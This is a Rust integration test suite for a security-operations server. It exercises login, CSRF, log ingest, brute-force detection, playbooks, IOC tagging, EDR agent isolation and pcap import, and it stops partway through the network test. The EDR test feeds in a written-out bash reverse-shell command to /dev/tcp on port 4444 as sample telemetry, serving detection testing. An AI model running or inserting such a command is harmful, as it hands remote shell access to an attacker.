//! The whole server in-process, without TLS: users and sessions, CSRF, both
//! ingest paths, search, a shipped rule raising an alert into an incident, a
//! dry-run playbook, and an IOC import tagging new events.

use axum::Router;
use axum::body::Body;
use axum::http::{Method, Request, StatusCode, header};
use http_body_util::BodyExt;
use secops_server::auth::{self, Role};
use secops_server::{App, Background, Config};
use serde_json::{Value, json};
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::{Duration, Instant};
use tower::ServiceExt;

const TOKEN: &str = "ingest-token-for-tests-0123456789";
const PASSWORD: &str = "a long test password";

fn repo() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../..")
}

struct Server {
    app: Arc<App>,
    bg: Option<Background>,
    router: Router,
    cookie: String,
    csrf: String,
    _dir: tempfile::TempDir,
}

struct Reply {
    status: StatusCode,
    body: Value,
}

impl Server {
    async fn start() -> Server {
        let dir = tempfile::tempdir().unwrap();
        let token_file = dir.path().join("ingest.token");
        std::fs::write(&token_file, format!("{TOKEN}\n")).unwrap();
        let cfg: Config = toml::from_str(&format!(
            r#"
            data_dir = {data:?}
            ui_dir = {ui:?}
            [web]
            bind = "127.0.0.1:0"
            [ingest]
            syslog_udp = "127.0.0.1:0"
            http_token_file = {token:?}
            [detect]
            rules_dir = {rules:?}
            playbooks_dir = {playbooks:?}
            [intel]
            inbox = {inbox:?}
            "#,
            data = dir.path().join("data"),
            ui = repo().join("ui"),
            token = token_file,
            rules = repo().join("rules"),
            playbooks = repo().join("playbooks"),
            inbox = dir.path().join("inbox"),
        ))
        .unwrap();
        // Only syslog UDP is on; the defaults would bind privileged ports.
        let cfg = Config {
            ingest: secops_server::config::Ingest {
                syslog_tcp: None,
                gelf_udp: None,
                gelf_tcp: None,
                ..cfg.ingest
            },
            ..cfg
        };
        let (app, bg) = App::start(cfg).await.unwrap();
        auth::create_user(&app.db(), "admin", PASSWORD, Role::Admin).unwrap();
        Server {
            router: secops_server::router(app.clone()),
            app,
            bg: Some(bg),
            cookie: String::new(),
            csrf: String::new(),
            _dir: dir,
        }
    }

    async fn send(&self, req: Request<Body>) -> Reply {
        let resp = self.router.clone().oneshot(req).await.unwrap();
        let status = resp.status();
        let bytes = resp.into_body().collect().await.unwrap().to_bytes();
        let body = serde_json::from_slice(&bytes).unwrap_or(Value::Null);
        Reply { status, body }
    }

    /// A request as the signed-in browser makes it: cookie, and CSRF on writes.
    async fn call(&self, method: Method, path: &str, body: Option<Value>) -> Reply {
        let mut b = Request::builder()
            .method(method.clone())
            .uri(path)
            .header(header::COOKIE, &self.cookie);
        if method != Method::GET {
            b = b.header("x-csrf-token", &self.csrf);
        }
        let req = match body {
            Some(v) => b
                .header(header::CONTENT_TYPE, "application/json")
                .body(Body::from(v.to_string())),
            None => b.body(Body::empty()),
        };
        self.send(req.unwrap()).await
    }

    async fn login(&mut self) {
        let req = Request::post("/api/login")
            .header(header::CONTENT_TYPE, "application/json")
            .body(Body::from(
                json!({"username": "admin", "password": PASSWORD}).to_string(),
            ))
            .unwrap();
        let resp = self.router.clone().oneshot(req).await.unwrap();
        assert_eq!(resp.status(), StatusCode::OK);
        let set = resp.headers()[header::SET_COOKIE].to_str().unwrap();
        assert!(set.contains("HttpOnly") && set.contains("Secure"));
        self.cookie = set.split(';').next().unwrap().to_owned();
        let bytes = resp.into_body().collect().await.unwrap().to_bytes();
        let v: Value = serde_json::from_slice(&bytes).unwrap();
        self.csrf = v["csrf"].as_str().unwrap().to_owned();
    }

    async fn ingest(&self, token: &str, body: Value) -> Reply {
        let req = Request::post("/api/ingest")
            .header(header::AUTHORIZATION, format!("Bearer {token}"))
            .header(header::CONTENT_TYPE, "application/json")
            .body(Body::from(body.to_string()))
            .unwrap();
        self.send(req).await
    }

    async fn search(&self, query: &str) -> Value {
        let r = self
            .call(
                Method::POST,
                "/api/search",
                Some(json!({"query": query, "from": "-1h", "limit": 100})),
            )
            .await;
        assert_eq!(r.status, StatusCode::OK, "{query}: {}", r.body);
        r.body
    }

    /// Repeats a check until it holds: the writer commits about once a second
    /// and playbooks run on their own queue, so results arrive a little later.
    async fn until<F, Fut>(&self, what: &str, mut f: F) -> Value
    where
        F: FnMut() -> Fut,
        Fut: std::future::Future<Output = Option<Value>>,
    {
        let deadline = Instant::now() + Duration::from_secs(20);
        loop {
            if let Some(v) = f().await {
                return v;
            }
            assert!(Instant::now() < deadline, "timed out waiting for {what}");
            tokio::time::sleep(Duration::from_millis(200)).await;
        }
    }
}

fn count(result: &Value) -> u64 {
    result["rows"][0]["count"].as_u64().unwrap_or(0)
}

#[tokio::test]
async fn a_notification_token_stays_bound_to_its_destination() {
    let mut s = Server::start().await;
    s.login().await;
    let path = "/api/connectors/home-assistant";
    let mut body = json!({"kind":"home-assistant","url":"https://ha.example.test"});
    assert_eq!(
        s.call(Method::PUT, path, Some(body.clone())).await.status,
        StatusCode::BAD_REQUEST
    );
    body["secret"] = json!("synthetic-one");
    let saved = s.call(Method::PUT, path, Some(body)).await;
    assert_eq!(saved.status, StatusCode::OK);
    assert_eq!(saved.body["secret_set"], true);
    assert!(saved.body.get("secret").is_none());
    let original = secops_playbook::get_connector(&s.app.db(), "home-assistant").unwrap();
    for change in [
        json!({"url":"https://other.example.test"}),
        json!({"kind":"http"}),
        json!({"secret":"   "}),
        json!({"url":"http://ha.example.test","secret":"synthetic-two"}),
    ] {
        assert_eq!(
            s.call(Method::PUT, path, Some(change)).await.status,
            StatusCode::BAD_REQUEST
        );
    }
    let update = s
        .call(
            Method::PUT,
            path,
            Some(json!({"url":"https://HA.example.test:443/","enabled":false,"secret":""})),
        )
        .await;
    assert_eq!(update.body["enabled"], false);
    assert_eq!(
        secops_playbook::get_connector(&s.app.db(), "home-assistant").unwrap(),
        original
    );
    let rotated = s
        .call(Method::PUT, path, Some(json!({"secret":"synthetic-two"})))
        .await;
    assert_eq!(rotated.body["enabled"], false);
    let current = secops_playbook::get_connector(&s.app.db(), "home-assistant").unwrap();
    assert_ne!(current.secret_ref, original.secret_ref);
    s.bg.take().unwrap().shutdown(&s.app).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_server_end_to_end() {
    let mut s = Server::start().await;

    // A second server must not mark this server's active runs interrupted.
    let duplicate = App::start(s.app.cfg.clone()).await.err().unwrap();
    assert!(
        duplicate
            .to_string()
            .contains("locking the SecOps data directory")
    );

    // Signed out, the API refuses and the UI is still served.
    let r = s.call(Method::GET, "/api/me", None).await;
    assert_eq!(r.status, StatusCode::UNAUTHORIZED);
    let resp = s
        .router
        .clone()
        .oneshot(Request::get("/").body(Body::empty()).unwrap())
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let csp = resp.headers()[header::CONTENT_SECURITY_POLICY]
        .to_str()
        .unwrap();
    assert!(csp.starts_with("default-src 'self'"));
    assert_eq!(resp.headers()[header::X_FRAME_OPTIONS], "DENY");
    assert_eq!(resp.headers()[header::REFERRER_POLICY], "no-referrer");
    assert!(
        resp.headers()
            .contains_key(header::STRICT_TRANSPORT_SECURITY)
    );
    let r = s.call(Method::GET, "/api/nothing-here", None).await;
    assert_eq!(r.status, StatusCode::NOT_FOUND);

    s.login().await;
    let me = s.call(Method::GET, "/api/me", None).await;
    assert_eq!(me.status, StatusCode::OK);
    assert_eq!(me.body["username"], "admin");

    // A write without the CSRF header is refused; with it, it goes through.
    let without = Request::post("/api/saved")
        .header(header::COOKIE, &s.cookie)
        .header(header::CONTENT_TYPE, "application/json")
        .body(Body::from(json!({"name": "x", "query": "*"}).to_string()))
        .unwrap();
    assert_eq!(s.send(without).await.status, StatusCode::FORBIDDEN);
    let saved = s
        .call(
            Method::POST,
            "/api/saved",
            Some(json!({"name": "everything", "query": "*", "range": "-24h"})),
        )
        .await;
    assert_eq!(saved.status, StatusCode::OK, "{}", saved.body);

    // Users: an analyst can be made, and the audit log shows both writes.
    let u = s
        .call(
            Method::POST,
            "/api/users",
            Some(
                json!({"username": "ann", "password": "another long password", "role": "analyst"}),
            ),
        )
        .await;
    assert_eq!(u.status, StatusCode::CREATED, "{}", u.body);
    let audit = s.call(Method::GET, "/api/audit", None).await;
    let actions: Vec<&str> = audit
        .body
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|e| e["action"].as_str())
        .collect();
    assert!(
        actions.contains(&"user.create") && actions.contains(&"saved.create"),
        "{actions:?}"
    );

    // HTTP ingest: the wrong token is refused; ten SSH failures from one
    // address go in and are found again by search.
    assert_eq!(
        s.ingest("wrong", json!({"message": "x"})).await.status,
        StatusCode::UNAUTHORIZED
    );
    let failures: Vec<Value> = (0..10)
        .map(|i| {
            json!({
                "host": "web1",
                "process": "sshd",
                "message": format!("Failed password for bob from 203.0.113.9 port {} ssh2", 40000 + i),
            })
        })
        .collect();
    let r = s.ingest(TOKEN, Value::Array(failures)).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
    assert_eq!(r.body["accepted"], 10);
    s.until("the HTTP events in search", || async {
        let r = s
            .search("src_ip=203.0.113.9 action=login_failure | stats count")
            .await;
        (count(&r) == 10).then_some(r)
    })
    .await;

    // Syslog over UDP to the listener's ephemeral port.
    let addr =
        s.bg.as_ref()
            .unwrap()
            .listener_addr("syslog-udp")
            .expect("syslog UDP listener");
    let sock = tokio::net::UdpSocket::bind("127.0.0.1:0").await.unwrap();
    // RFC 5424 with the current time, so it falls inside the search range.
    let now = time::OffsetDateTime::now_utc()
        .format(&time::format_description::well_known::Rfc3339)
        .unwrap();
    let line = format!(
        "<38>1 {now} db1 sshd 311 - - Accepted password for carol from 198.51.100.4 port 51000 ssh2"
    );
    sock.send_to(line.as_bytes(), addr).await.unwrap();
    s.until("the syslog event in search", || async {
        let r = s.search("host=db1 user=carol | stats count").await;
        (count(&r) == 1).then_some(r)
    })
    .await;

    // The shipped brute-force rule fired and its alert opened an incident.
    let inc = s
        .until("an incident for the brute force", || async {
            let r = s
                .call(Method::GET, "/api/alerts?rule=ssh-brute-force", None)
                .await;
            let alerts = r.body.as_array()?;
            let id = alerts.first()?["incident_id"].as_str()?.to_owned();
            Some(Value::String(id))
        })
        .await;
    let inc = inc.as_str().unwrap();
    let detail = s
        .call(Method::GET, &format!("/api/incidents/{inc}"), None)
        .await;
    assert_eq!(detail.status, StatusCode::OK, "{}", detail.body);
    assert!(
        detail.body["alerts"]
            .as_array()
            .unwrap()
            .iter()
            .any(|a| a["rule_id"] == "ssh-brute-force")
    );
    let list = s
        .call(Method::GET, "/api/incidents?status=open", None)
        .await;
    assert!(list.body.as_array().unwrap().iter().any(|i| i["id"] == inc));
    // The alert is in the store as an event too, which the rule list counts.
    let rules = s.call(Method::GET, "/api/rules", None).await;
    let bf = rules
        .body
        .as_array()
        .unwrap()
        .iter()
        .find(|r| r["id"] == "ssh-brute-force")
        .unwrap()
        .clone();
    assert_eq!(bf["source"], "shipped");

    // The alert also triggered the shipped triage playbook, which stops at
    // its approval step.
    s.until("the triggered playbook run", || async {
        let r = s
            .call(Method::GET, &format!("/api/runs?incident={inc}"), None)
            .await;
        r.body
            .as_array()?
            .iter()
            .find(|run| run["playbook"] == "brute-force-triage" && run["dry_run"] == false)
            .cloned()
    })
    .await;

    // A dry run by hand changes nothing and reports each step.
    let run = s
        .call(
            Method::POST,
            "/api/playbooks/brute-force-triage/run",
            Some(json!({"incident_id": inc, "dry_run": true})),
        )
        .await;
    assert_eq!(run.status, StatusCode::OK, "{}", run.body);
    assert_eq!(run.body["dry_run"], true);
    let steps = run.body["steps"].as_array().unwrap();
    assert!(!steps.is_empty());
    assert!(steps.iter().all(|st| st["output"].is_string()));

    // The builder's graph comes back in the UI's shape.
    let pb = s
        .call(Method::GET, "/api/playbooks/brute-force-triage", None)
        .await;
    let nodes = pb.body["graph"]["nodes"].as_array().unwrap();
    assert!(
        nodes
            .iter()
            .any(|n| n["kind"] == "trigger" && n["params"]["on"] == "alert")
    );
    assert!(
        nodes
            .iter()
            .all(|n| n.get("name").is_some() && n.get("params").is_some())
    );

    // An IOC list import, then a new event from that address is tagged.
    let boundary = "socboundary";
    let form = format!(
        "--{boundary}\r\nContent-Disposition: form-data; name=\"source\"\r\n\r\nTest Feed\r\n\
         --{boundary}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"bad.txt\"\r\n\
         Content-Type: text/plain\r\n\r\n192.0.2.66\r\nevil.example\r\n--{boundary}--\r\n"
    );
    let req = Request::post("/api/intel/import")
        .header(header::COOKIE, &s.cookie)
        .header("x-csrf-token", &s.csrf)
        .header(
            header::CONTENT_TYPE,
            format!("multipart/form-data; boundary={boundary}"),
        )
        .body(Body::from(form))
        .unwrap();
    let imported = s.send(req).await;
    assert_eq!(imported.status, StatusCode::OK, "{}", imported.body);
    assert_eq!(imported.body["added"], 2, "{}", imported.body);
    let r = s
        .ingest(
            TOKEN,
            json!({"host": "fw1", "message": "blocked", "src_ip": "192.0.2.66", "dst_ip": "10.0.0.5"}),
        )
        .await;
    assert_eq!(r.status, StatusCode::OK);
    let tagged = s
        .until("the IOC tag on the new event", || async {
            let r = s.search("src_ip=192.0.2.66").await;
            let row = r["rows"].as_array()?.first()?.clone();
            Some(row)
        })
        .await;
    let tags = tagged["tags"].to_string();
    assert!(tags.contains("ioc:test-feed"), "{tagged}");
    // The query engine's IOC lookup uses the same indicators.
    let r = s
        .search("host=fw1 | lookup ioc src_ip | where ioc=true | stats count")
        .await;
    assert_eq!(count(&r), 1, "{r}");

    // Viewers read but do not write.
    auth::create_user(&s.app.db(), "vic", PASSWORD, Role::Viewer).unwrap();
    let admin = (s.cookie.clone(), s.csrf.clone());
    let req = Request::post("/api/login")
        .header(header::CONTENT_TYPE, "application/json")
        .body(Body::from(
            json!({"username": "vic", "password": PASSWORD}).to_string(),
        ))
        .unwrap();
    let resp = s.router.clone().oneshot(req).await.unwrap();
    s.cookie = resp.headers()[header::SET_COOKIE]
        .to_str()
        .unwrap()
        .split(';')
        .next()
        .unwrap()
        .to_owned();
    let bytes = resp.into_body().collect().await.unwrap().to_bytes();
    s.csrf = serde_json::from_slice::<Value>(&bytes).unwrap()["csrf"]
        .as_str()
        .unwrap()
        .to_owned();
    assert_eq!(
        s.call(Method::GET, "/api/overview", None).await.status,
        StatusCode::OK
    );
    assert_eq!(
        s.call(Method::GET, "/api/sources", None).await.status,
        StatusCode::OK
    );
    let r = s
        .call(
            Method::PATCH,
            "/api/rules/ssh-brute-force",
            Some(json!({"enabled": false})),
        )
        .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    let r = s
        .call(
            Method::PATCH,
            &format!("/api/incidents/{inc}"),
            Some(json!({"status": "active"})),
        )
        .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    (s.cookie, s.csrf) = admin;

    // Shutdown drains and commits; what was accepted is still there after.
    let bg = s.bg.take().unwrap();
    bg.shutdown(&s.app).await;
    let n = s
        .app
        .store
        .count(
            &secops_store::Filter::All,
            secops_core::TimeRange::last(time::Duration::hours(1)),
        )
        .unwrap();
    assert!(n >= 12, "{n}");
}

impl Server {
    /// A request as an enrolled agent makes it: no cookie, the Agent header.
    async fn agent(&self, method: Method, path: &str, auth: &str, body: Vec<u8>) -> Reply {
        let req = Request::builder()
            .method(method)
            .uri(path)
            .header(header::AUTHORIZATION, auth)
            .header(header::CONTENT_TYPE, "application/json")
            .body(Body::from(body))
            .unwrap();
        self.send(req).await
    }
}

fn proc_event(entity: &str, parent: &str, pid: u32, name: &str, cmd: &str) -> Value {
    let now = time::OffsetDateTime::now_utc()
        .format(&time::format_description::well_known::Rfc3339)
        .unwrap();
    json!({
        "id": uuid::Uuid::now_v7(), "time": now, "received": now,
        "source": "spoofed", "kind": "edr.process", "host": "spoofed-host",
        "severity": "info", "message": format!("{name} started"),
        "process": name, "action": "process_start", "user": "www-data",
        "fields": {
            "process.entity_id": entity, "process.parent.entity_id": parent,
            "process.pid": pid.to_string(), "process.executable": format!("/usr/bin/{name}"),
            "process.command_line": cmd, "agent.id": "someone-else",
        }
    })
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn endpoint_agents_enroll_report_and_take_response_actions() {
    let mut s = Server::start().await;
    s.login().await;

    // An admin makes a one-use token; it is shown once and enrolls one host.
    let t = s
        .call(
            Method::POST,
            "/api/fleet/tokens",
            Some(json!({"label": "web9", "hours": 1, "max_uses": 1})),
        )
        .await;
    assert_eq!(t.status, StatusCode::CREATED, "{}", t.body);
    let token = t.body["token"].as_str().unwrap().to_owned();
    let enroll = json!({"token": token, "hostname": "web9", "machine_id": "m-9",
        "os": "Arch Linux", "kernel": "6.12.1-hardened", "version": "0.1.0"});
    let r = s
        .send(
            Request::post("/api/agent/enroll")
                .header(header::CONTENT_TYPE, "application/json")
                .body(Body::from(enroll.to_string()))
                .unwrap(),
        )
        .await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
    let agent_id = r.body["agent_id"].as_str().unwrap().to_owned();
    let auth = format!("Agent {agent_id}:{}", r.body["secret"].as_str().unwrap());
    assert!(r.body["policy"]["telemetry"]["process"].as_bool().unwrap());
    let again = s
        .send(
            Request::post("/api/agent/enroll")
                .body(Body::from(enroll.to_string()))
                .unwrap(),
        )
        .await;
    assert_eq!(again.status, StatusCode::UNAUTHORIZED, "the token is spent");
    let bad = s
        .agent(
            Method::POST,
            "/api/agent/heartbeat",
            &format!("Agent {agent_id}:nope"),
            b"{}".to_vec(),
        )
        .await;
    assert_eq!(bad.status, StatusCode::UNAUTHORIZED);

    // A gzip heartbeat with no session and no CSRF token.
    use std::io::Write;
    let mut gz = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::fast());
    gz.write_all(
        json!({"version": "0.1.0", "uptime_s": 5})
            .to_string()
            .as_bytes(),
    )
    .unwrap();
    let req = Request::post("/api/agent/heartbeat")
        .header(header::AUTHORIZATION, &auth)
        .header(header::CONTENT_ENCODING, "gzip")
        .body(Body::from(gz.finish().unwrap()))
        .unwrap();
    let hb = s.send(req).await;
    assert_eq!(hb.status, StatusCode::OK, "{}", hb.body);
    assert_eq!(hb.body["commands"], json!([]));

    // Telemetry: a web server spawning a reverse shell. Identity fields are
    // the server's to set, and kinds an agent may not report are refused.
    let shell = "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1";
    let events = json!([
        proc_event("e-nginx", "e-init", 300, "nginx", "nginx: worker process"),
        proc_event("e-bash", "e-nginx", 301, "bash", shell),
        {"id": uuid::Uuid::now_v7(), "time": "2026-12-15T12:00:00Z", "received": "2026-12-15T12:00:00Z",
         "source": "x", "kind": "alert", "host": "x", "severity": "critical", "message": "fake alert"},
    ]);
    let r = s
        .agent(
            Method::POST,
            "/api/agent/events",
            &auth,
            events.to_string().into_bytes(),
        )
        .await;
    assert_eq!(r.body, json!({"accepted": 2, "refused": 1}));
    let found = s
        .until("the agent's events", || async {
            let r = s.search("kind=edr.process host=web9 | stats count").await;
            (count(&r) == 2).then_some(r)
        })
        .await;
    assert_eq!(count(&found), 2);
    let r = s
        .search("kind=edr.process agent.id=someone-else | stats count")
        .await;
    assert_eq!(count(&r), 0, "agent.id comes from the authenticated agent");

    // The shipped rule fires and the alert lands in an incident with a storyline.
    let alert = s
        .until("the reverse shell alert", || async {
            let r = s
                .call(Method::GET, "/api/alerts?rule=edr-reverse-shell", None)
                .await;
            r.body.as_array().and_then(|a| a.first().cloned())
        })
        .await;
    let inc = alert["incident_id"].as_str().unwrap().to_owned();
    let story = s
        .call(
            Method::GET,
            &format!("/api/edr/storyline?alert={}", alert["id"].as_str().unwrap()),
            None,
        )
        .await;
    assert_eq!(story.status, StatusCode::OK, "{}", story.body);
    let ids: Vec<&str> = story.body["graph"]["nodes"]
        .as_array()
        .unwrap()
        .iter()
        .map(|n| n["id"].as_str().unwrap())
        .collect();
    assert!(
        ids.contains(&"e-bash") && ids.contains(&"e-nginx"),
        "{ids:?}"
    );
    let tree = s
        .call(Method::GET, "/api/edr/tree?entity_id=e-bash", None)
        .await;
    assert_eq!(tree.body["processes"].as_array().unwrap().len(), 2);

    // An analyst isolates the host under the incident; the agent picks it up
    // with its next heartbeat and reports back.
    let r = s
        .call(
            Method::POST,
            &format!("/api/fleet/agents/{agent_id}/actions/isolate"),
            Some(json!({"minutes": 30, "incident_id": inc})),
        )
        .await;
    assert_eq!(r.status, StatusCode::CREATED, "{}", r.body);
    let cmd = r.body["id"].as_str().unwrap().to_owned();
    let bad = s
        .call(
            Method::POST,
            &format!("/api/fleet/agents/{agent_id}/actions/live"),
            Some(json!({"command": "bash"})),
        )
        .await;
    assert_eq!(
        bad.status,
        StatusCode::BAD_REQUEST,
        "not in the policy allowlist"
    );
    let hb = s
        .agent(
            Method::POST,
            "/api/agent/heartbeat",
            &auth,
            b"{\"version\":\"0.1.0\"}".to_vec(),
        )
        .await;
    assert_eq!(hb.body["commands"][0]["action"], "isolate", "{}", hb.body);
    assert_eq!(hb.body["commands"][0]["args"]["minutes"], 30);
    let r = s
        .agent(
            Method::POST,
            &format!("/api/agent/commands/{cmd}/result"),
            &auth,
            json!({"status": "done", "output": {"until": "2030-01-01T00:00:00Z"}})
                .to_string()
                .into_bytes(),
        )
        .await;
    assert_eq!(r.body["state"], "done", "{}", r.body);
    let a = s
        .call(Method::GET, &format!("/api/fleet/agents/{agent_id}"), None)
        .await;
    assert_eq!(a.body["agent"]["isolated"], true);
    s.until("the isolation alert", || async {
        let r = s
            .call(Method::GET, "/api/alerts?rule=edr-isolation-applied", None)
            .await;
        r.body
            .as_array()
            .filter(|a| !a.is_empty())
            .cloned()
            .map(Value::from)
    })
    .await;
    let d = s
        .call(Method::GET, &format!("/api/incidents/{inc}"), None)
        .await;
    let texts: Vec<&str> = d.body["timeline"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|e| e["kind"] == "action")
        .map(|e| e["text"].as_str().unwrap())
        .collect();
    assert!(
        texts
            .iter()
            .any(|t| t.starts_with("Isolate web9 for 30 minutes")),
        "{texts:?}"
    );
    assert!(
        texts.iter().any(|t| t.contains("isolate done")),
        "{texts:?}"
    );

    // Triage: the bundle goes up as a file and comes back for an analyst.
    let r = s
        .call(
            Method::POST,
            &format!("/api/fleet/agents/{agent_id}/actions/triage"),
            Some(json!({})),
        )
        .await;
    let triage = r.body["id"].as_str().unwrap().to_owned();
    s.agent(Method::POST, "/api/agent/heartbeat", &auth, b"{}".to_vec())
        .await;
    let up = s
        .agent(
            Method::PUT,
            &format!("/api/agent/files/{triage}"),
            &auth,
            b"{\"processes\":[]}".to_vec(),
        )
        .await;
    assert_eq!(up.status, StatusCode::OK, "{}", up.body);
    let sha = up.body["sha256"].as_str().unwrap().to_owned();
    let resp = s
        .router
        .clone()
        .oneshot(
            Request::get(format!("/api/fleet/files/{sha}"))
                .header(header::COOKIE, &s.cookie)
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    assert_eq!(
        resp.headers()[header::CONTENT_TYPE],
        "application/octet-stream"
    );
    let bytes = resp.into_body().collect().await.unwrap().to_bytes();
    assert_eq!(&bytes[..], b"{\"processes\":[]}");

    // The containment playbook was triggered and waits for approval;
    // approving it queues isolation and triage through the agent connector.
    let run = s
        .until("the containment run", || async {
            let r = s
                .call(Method::GET, "/api/runs?playbook=endpoint-containment", None)
                .await;
            r.body.as_array().and_then(|a| a.first().cloned())
        })
        .await;
    assert_eq!(run["status"], "waiting_approval", "{run}");
    let r = s
        .call(
            Method::POST,
            &format!("/api/runs/{}/approve", run["id"].as_str().unwrap()),
            Some(json!({"approve": true, "comment": ""})),
        )
        .await;
    assert_eq!(r.body["status"], "done", "{}", r.body);
    let cmds = s
        .call(
            Method::GET,
            &format!("/api/fleet/commands?agent={agent_id}"),
            None,
        )
        .await;
    let queued: Vec<(&str, &str)> = cmds
        .body
        .as_array()
        .unwrap()
        .iter()
        .filter(|c| c["state"] == "queued")
        .map(|c| (c["action"].as_str().unwrap(), c["author"].as_str().unwrap()))
        .collect();
    assert!(
        queued.contains(&("isolate", "playbook:endpoint-containment")),
        "{queued:?}"
    );
    assert!(
        queued.contains(&("triage", "playbook:endpoint-containment")),
        "{queued:?}"
    );

    // Every action is in the audit log.
    let audit = s.call(Method::GET, "/api/audit?limit=200", None).await;
    let actions: Vec<&str> = audit
        .body
        .as_array()
        .unwrap()
        .iter()
        .map(|e| e["action"].as_str().unwrap())
        .collect();
    for want in [
        "fleet.token_create",
        "agent.enroll",
        "fleet.isolate",
        "fleet.triage",
        "fleet.file_download",
    ] {
        assert!(actions.contains(&want), "{want} not audited: {actions:?}");
    }
    let bg = s.bg.take().unwrap();
    bg.shutdown(&s.app).await;
}
/// An Ethernet/IPv4 frame around a UDP or TCP segment (checksums left zero).
fn frame(src: [u8; 4], dst: [u8; 4], l4: &[u8], proto: u8) -> Vec<u8> {
    // Each address gets its own MAC, as on a real link.
    let mut f = vec![2, 0, 0, 0, 0, dst[3], 2, 0, 0, 0, 0, src[3], 8, 0];
    let len = (20 + l4.len()) as u16;
    f.extend_from_slice(&[0x45, 0]);
    f.extend_from_slice(&len.to_be_bytes());
    f.extend_from_slice(&[0, 1, 0x40, 0, 64, proto, 0, 0]);
    f.extend_from_slice(&src);
    f.extend_from_slice(&dst);
    f.extend_from_slice(l4);
    f
}

fn udp(sp: u16, dp: u16, payload: &[u8]) -> Vec<u8> {
    let mut u = sp.to_be_bytes().to_vec();
    u.extend_from_slice(&dp.to_be_bytes());
    u.extend_from_slice(&((8 + payload.len()) as u16).to_be_bytes());
    u.extend_from_slice(&[0, 0]);
    u.extend_from_slice(payload);
    u
}

fn tcp(sp: u16, dp: u16, seq: u32, flags: u8) -> Vec<u8> {
    let mut t = sp.to_be_bytes().to_vec();
    t.extend_from_slice(&dp.to_be_bytes());
    t.extend_from_slice(&seq.to_be_bytes());
    t.extend_from_slice(&0u32.to_be_bytes());
    t.extend_from_slice(&[0x50, flags, 0xff, 0xff, 0, 0, 0, 0]);
    t
}

fn dns_query(id: u16, name: &str, response: bool) -> Vec<u8> {
    let mut m = id.to_be_bytes().to_vec();
    m.extend_from_slice(if response {
        &[0x81, 0x80]
    } else {
        &[0x01, 0x00]
    });
    m.extend_from_slice(&[0, 1, 0, 0, 0, 0, 0, 0]);
    for label in name.split('.') {
        m.push(label.len() as u8);
        m.extend_from_slice(label.as_bytes());
    }
    m.extend_from_slice(&[0, 0, 1, 0, 1]);
    m
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_network_api() {
    let mut s = Server::start().await;
    s.login().await;

    // A capture: a DNS lookup and a TCP connection that completes.
    let (c, r, w) = ([10, 0, 0, 5], [10, 0, 0, 1], [10, 0, 0, 9]);
    let frames = [
        frame(
            c,
            r,
            &udp(53001, 53, &dns_query(7, "www.example.org", false)),
            17,
        ),
        frame(
            r,
            c,
            &udp(53, 53001, &dns_query(7, "www.example.org", true)),
            17,
        ),
        frame(c, w, &tcp(50000, 8080, 1, 0x02), 6),
        frame(w, c, &tcp(8080, 50000, 9, 0x12), 6),
        frame(c, w, &tcp(50000, 8080, 2, 0x11), 6),
        frame(w, c, &tcp(8080, 50000, 10, 0x11), 6),
    ];
    let t0 = time::OffsetDateTime::now_utc().unix_timestamp_nanos() as i64 - 60_000_000_000;
    let mut pw = secops_ndr::pcap::PcapWriter::new(Vec::new(), 1, 65535).unwrap();
    for (i, f) in frames.iter().enumerate() {
        pw.write(t0 + i as i64 * 1_000_000, f, f.len()).unwrap();
    }
    let pcap = pw.into_inner();
    let boundary = "ndrboundary";
    let mut form = format!(
        "--{boundary}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"t.pcap\"\r\n\
         Content-Type: application/vnd.tcpdump.pcap\r\n\r\n"
    )
    .into_bytes();
    form.extend_from_slice(&pcap);
    form.extend_from_slice(format!("\r\n--{boundary}--\r\n").as_bytes());
    let req = Request::post("/api/network/pcap")
        .header(header::COOKIE, &s.cookie)
        .header("x-csrf-token", &s.csrf)
        .header(
            header::CONTENT_TYPE,
            format!("multipart/form-data; boundary={boundary}"),
        )
        .body(Body::from(form))
        .unwrap();
    let up = s.send(req).await;
    assert_eq!(up.status, StatusCode::OK, "{}", up.body);
    assert_eq!(up.body["packets"], 6, "{}", up.body);
    assert_eq!(up.body["flows"], 2, "{}", up.body);

    let conn = s
        .until("the imported connection", || async {
            let r = s.search("kind=ndr.conn destination.port=8080").await;
            r["rows"].as_array()?.first().cloned()
        })
        .await;
    let cid = conn["network.community_id"].as_str().unwrap().to_owned();
    assert_eq!(conn["source"], "pcap");

    let f = s
        .call(
            Method::GET,
            &format!("/api/network/flow?id={}", urlencode(&cid)),
            None,
        )
        .await;
    assert_eq!(f.status, StatusCode::OK, "{}", f.body);
    assert_eq!(f.body["conns"].as_array().unwrap().len(), 1, "{}", f.body);
    assert_eq!(f.body["conns"][0]["fields"]["conn.state"], "SF");
    assert_eq!(f.body["pcap"]["available"], false);

    s.until("DNS in the summary", || async {
        let r = s.call(Method::GET, "/api/network/summary", None).await;
        assert_eq!(r.status, StatusCode::OK, "{}", r.body);
        let names = r.body["top_dns"].to_string();
        (names.contains("www.example.org") && r.body["totals"]["conns"].as_u64()? >= 2)
            .then_some(r.body)
    })
    .await;
    let dns = s.search("kind=ndr.dns").await;
    assert_eq!(
        dns["rows"][0]["dns.question.registered_domain"], "example.org",
        "{dns}"
    );

    let assets = s.call(Method::GET, "/api/network/assets", None).await;
    assert_eq!(assets.status, StatusCode::OK);
    let list = assets.body.as_array().unwrap();
    assert!(
        list.iter().any(|a| a["ip"] == "10.0.0.9"),
        "{}",
        assets.body
    );
    let one = s
        .call(Method::GET, "/api/network/assets/10.0.0.9", None)
        .await;
    assert_eq!(one.status, StatusCode::OK, "{}", one.body);
